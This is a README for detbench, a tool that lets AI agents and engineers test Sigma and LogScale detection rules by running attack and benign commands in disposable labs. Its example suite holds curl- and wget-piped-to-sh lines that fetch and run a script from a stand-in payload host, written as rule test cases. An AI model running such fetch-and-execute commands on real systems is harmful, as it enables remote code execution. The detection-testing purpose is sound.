# detbench

A detection engineering workbench for AI agents. It starts a clean lab on your laptop, runs attack and benign
commands in it, checks a rule against the events, and tells the agent exactly why a case passed or failed.

Use it from the command line, or point Claude, Codex, Cursor or any other MCP client at it.

```mermaid
flowchart LR
    agent["AI agent"] -->|MCP tools| server["detbench mcp"]
    engineer["Engineer"] -->|CLI| core
    server --> core["Workbench"]
    core --> runner["Verification runner"]
    runner --> manager["Lab manager"]
    manager --> driver["Lab driver<br/>docker, hyperv, qemu, lima, local-mock"]
    manager --> sensor["Sensor<br/>built-in, Sysmon, Falcon, custom"]
    driver --> lab["Disposable lab"]
    sensor --> lab
    lab -->|events| verifier["Verifier<br/>local Sigma, LogScale"]
    runner --> verifier
    verifier -->|scorecard and feedback| runner
```

## Quickstart

```bash
git clone <this repository> detbench && cd detbench
python3 -m venv .venv && .venv/bin/pip install -e ".[dev]"
.venv/bin/detbench verify examples/suites/linux_curl_pipe_sh.detbench.yaml
```

This works without Docker, a VM or a license. The example uses a simulated lab, which parses each command into events
and never runs it. The last evasion in the suite gets past the rule on purpose, so that you can see a gap in the report.

Try the Windows rule on any OS:

```bash
.venv/bin/detbench verify examples/suites/windows_encoded_powershell.detbench.yaml
```

Set up your own profile. `init` asks for whatever you leave out:

```bash
.venv/bin/detbench init
.venv/bin/detbench init --os linux --driver docker --sensor local-telemetry --telemetry local-sigma --profile-name dev
.venv/bin/detbench doctor
```

## What a suite looks like

```yaml
name: linux-curl-pipe-sh
profile: local-mock
rule_path: ../rules/linux_curl_pipe_sh.yml
true_positives:
  - name: curl piped to sh
    command: sh -c 'curl -fsSL http://payload.example.com/install.sh | sh'
false_positives:
  - name: json piped to jq
    command: sh -c 'curl -s https://api.example.com/v1/items | jq .'
evasion_mutations:
  - name: wget in place of curl
    command: sh -c 'wget -qO- http://payload.example.com/install.sh | sh'
```

`rule_path` is relative to the suite file. Use `rule_inline` to put the rule in the suite.

| Score | Meaning |
|---|---|
| `recall` | Share of attack cases where the rule fired |
| `fp_rate` | Share of benign cases where the rule fired |
| `evasion_survival` | Share of mutated attacks that the rule still caught. Higher is better |

The verdict is `pass` when every case passes, `pass-with-evasion-gaps` when only mutations got through, and `fail` when
an attack was missed or a benign case fired. `verify` exits 0 for the first two, 1 for `fail`, and 2 for an error.

## Connect an agent

Use absolute paths, because the client chooses the working directory.

Claude Code and Cursor (`.mcp.json` or `.cursor/mcp.json`):

```json
{
  "mcpServers": {
    "detbench": {
      "command": "/path/to/detbench/.venv/bin/detbench",
      "args": ["--config", "/path/to/detbench.yaml", "mcp"]
    }
  }
}
```

Codex (`~/.codex/config.toml`):

```toml
[mcp_servers.detbench]
command = "/path/to/detbench/.venv/bin/detbench"
args = ["--config", "/path/to/detbench.yaml", "mcp"]
```

On Windows the command is `C:\\path\\to\\detbench\\.venv\\Scripts\\detbench.exe`.

Leave out `--config` and its path if you only want the built-in profiles.

Then give the agent the workflow. For Claude Code, copy the folder `skills/detection-engineering-workbench` to
`~/.claude/skills/`. For other agents, add `SKILL.md` to their instructions.

| Tool | Use |
|---|---|
| `lab_doctor` | Which drivers work here, which variables are missing |
| `lab_list_profiles` | Profiles to choose from |
| `lab_up`, `lab_status` | Start a lab, list labs |
| `lab_exec` | Run a command and get its events |
| `lab_telemetry` | Read recorded events, or only those a rule matches |
| `lab_verify` | Run a suite and get the scorecard |
| `lab_revert` | Go back to the `baseline` snapshot |
| `lab_nuke` | Destroy the lab and clean up its sensor |

## Lab drivers

| Driver | Host | Guest | Reset |
|---|---|---|---|
| `local-mock` | any | simulated Linux or Windows | new folder |
| `docker` | any with Docker | Linux container, or Windows through `dockurr/windows` on a KVM host | new container |
| `hyperv` | Windows Pro or Enterprise | Windows VM | checkpoint |
| `qemu` | Linux, macOS | any image with SSH | copy-on-write overlay |
| `lima` | Linux, macOS | Linux VM | new VM, or snapshot with `vm_type: qemu` |

See [examples/detbench.example.yaml](examples/detbench.example.yaml) for a profile of each kind.

`local-mock` has a second mode, `driver_options.mode: execute`. It runs commands **on your machine as your user**, in a
separate folder with a trimmed environment. That is not a sandbox. Use it only for harmless commands.

## Where the events come from

This decides how much a passing test proves.

| Sensor | Events |
|---|---|
| `local-telemetry` | Process events derived from the command line that detbench ran, plus JSON lines that tools in the lab append to `/var/log/detbench/telemetry.jsonl` or `C:\ProgramData\detbench\telemetry.jsonl` |
| `sysmon` | Real Sysmon events read from the guest. Nothing is derived |
| `crowdstrike-falcon` | Real sensor data in your tenant, checked with the `logscale` verifier. With `local-sigma`, only derived events are checked |
| `custom` | Same as `local-telemetry`, after your install script |

Derived events are a static reading of the command. They do not include what a downloaded or decoded script does, and
they do not expand variables. A process counts even if the program is missing in the lab, and the report warns you when
that happens. Use Sysmon or Falcon before you ship a rule.

detbench starts each command through a shell, so the first event is often `sh -c <your command>` or `cmd.exe /c <your
command>`. The report warns you when a rule matched nothing but that shell.

Every event carries its origin in `raw.detbench.source`: `simulated`, `derived-from-command` or `sensor`.

## Sigma support

- Selections as maps, lists of maps, and keyword lists. Values match without regard to case, with `*` and `?` wildcards.
- Modifiers: `contains`, `startswith`, `endswith`, `all`, `re` (with `i`, `m`, `s`), `cased`, `base64`, `base64offset`,
  `wide`, `utf16le`, `utf16be`, `utf16`, `windash`, `cidr`, `exists`, `lt`, `lte`, `gt`, `gte`.
- Conditions: `and`, `or`, `not`, parentheses, `1 of`, `any of` and `all of` with a pattern or `them`.
- `logsource.product` and `logsource.category` must fit the event.

Correlation rules, `timeframe`, aggregation such as `| count()`, `fieldref` and `expand` are rejected with an error.

## Work laptop guide

### 1. Ask first

Enrolling lab hosts in a company Falcon tenant creates real detections and uses licenses. Get approval from your Falcon
admin and tell the SOC which grouping tag you use.

### 2. Prepare Falcon

1. Download the sensor: **Host setup and management > Deploy > Sensor downloads**. Copy the CID with checksum.
2. Create a host group with an assignment rule on the grouping tag `detbench-ephemeral`, with its own prevention policy.
3. Optional: create an API client with **Hosts** read and write, so that `nuke` can hide the lab host.
4. Copy `.env.example` to `.env` and fill in `FALCON_CID`, `FALCON_CLIENT_ID`, `FALCON_CLIENT_SECRET`. Set
   `FALCON_BASE_URL` for your cloud, for example `https://api.us-2.crowdstrike.com`.

detbench refuses an empty grouping tag. Before it hides a host, it checks that the host carries your tag.

### 3. Choose a lab

**Windows laptop: Hyper-V.** This is the best fit for Falcon.

1. Turn on Hyper-V and join the local **Hyper-V Administrators** group.
2. Create a Windows VM called `detbench-win11` and finish Windows setup.
3. Set `DETBENCH_VM_USER` and `DETBENCH_VM_PASSWORD` in `.env` to a guest administrator.
4. Run `detbench init --os windows --driver hyperv --sensor crowdstrike-falcon --telemetry logscale --profile-name win`.
5. Run `detbench doctor`, then `detbench up win`.

`up` takes a checkpoint and `nuke` restores it. If you install the sensor in the VM yourself and give it the grouping
tag, every run reuses one Falcon host. detbench sees the running sensor, skips the install, and keeps the host on
`nuke`. If detbench installs the sensor, each lab is a new Falcon host, and `nuke` hides it. One lab can use a VM at a time.

**Linux: QEMU.** Prepare a qcow2 image with an SSH server, your public key, and a user with passwordless sudo. Set
`image_or_vm`, `driver_options.ssh_user` and `driver_options.ssh_key`. The base image is never changed.

**macOS: Lima 2 or QEMU.** `detbench init --os linux --driver lima` is enough. Host folder mounts are turned off.

**Docker.** Good for quick Linux tests with `local-telemetry`. The Falcon host sensor and Sysmon need a kernel of their
own, so use a VM driver for them. `dockurr/windows` runs a real Windows VM, needs a Linux host with KVM, and takes a
long time to install on first start.

### 4. Check rules in LogScale or Next-Gen SIEM

Set `telemetry.kind: logscale` and put the native query next to the Sigma rule: `rule.yml` and `rule.cql`. A suite may
also point `rule_path` straight at a `.cql` file. detbench limits each query to the lab host and to the time of the case,
and waits up to `ingest_timeout_seconds` for the data to arrive. Keep the clocks of the laptop and the guest in sync: the
time window has no slack, so a guest that runs a few seconds off looks like a missed attack.

- LogScale: set `LOGSCALE_URL` to your server, for example `https://cloud.us.humio.com`, and `LOGSCALE_TOKEN`.
- Falcon Next-Gen SIEM: set `LOGSCALE_URL` to your Falcon API URL plus `/humio`, and use the repository `search-all`.
  If `LOGSCALE_TOKEN` is empty, detbench logs in with the Falcon API client. That client
  also needs a scope that allows Next-Gen SIEM searches. Check the exact scope name in your console.

Splunk and Sentinel are adapters without a client. Subclass `SplunkVerifier` or `SentinelVerifier` in
`detbench.telemetry.siem_stubs` and implement `search()`.

## What has been tested

The test suite runs `local-mock` for real. The Docker, Hyper-V, QEMU, Lima, Falcon and LogScale code is tested against
fake commands and fake HTTP responses only. The LogScale, Next-Gen SIEM and Falcon calls follow the
public LogScale docs and the FalconPy endpoint list. The Falcon tag filter and the API scopes named here have not been
confirmed against a live tenant. Expect to fix small things on the first run against the real ones.

## Files and secrets

- `.detbench/` holds the lab list, the events and the QEMU overlays. It is in `.gitignore`.
- Secrets come from environment variables or `.env`. Profiles hold only the variable names.
- Known secret values are replaced with `[redacted:NAME]` in events, output and error messages.
- `DETBENCH_CONFIG` and `DETBENCH_STATE_DIR` change where detbench looks for its config and state.

## Development

```bash
.venv/bin/pytest
.venv/bin/ruff check . && .venv/bin/ruff format --check .
```

MIT license.
